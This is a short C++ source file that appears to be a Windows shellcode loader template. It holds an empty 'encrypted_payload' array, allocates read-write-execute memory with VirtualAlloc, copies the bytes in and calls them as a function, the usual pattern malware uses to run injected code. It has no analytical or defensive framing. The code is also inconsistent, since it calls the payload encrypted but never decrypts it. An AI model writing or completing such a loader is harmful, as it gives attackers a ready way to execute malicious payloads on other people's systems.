#include <vector>
#include <cstdint>
#include <windows.h>

std::vector<uint8_t> encrypted_payload = {
  // Payload bytes will be inserted here
};

int main(){
  auto sz  = encrypted_payload.size();
  void *buf = VirtualAlloc(NULL, sz, MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE);
  memcpy(buf, encrypted_payload.data(), sz);
  ((void(*)())buf)();
  return 0;
}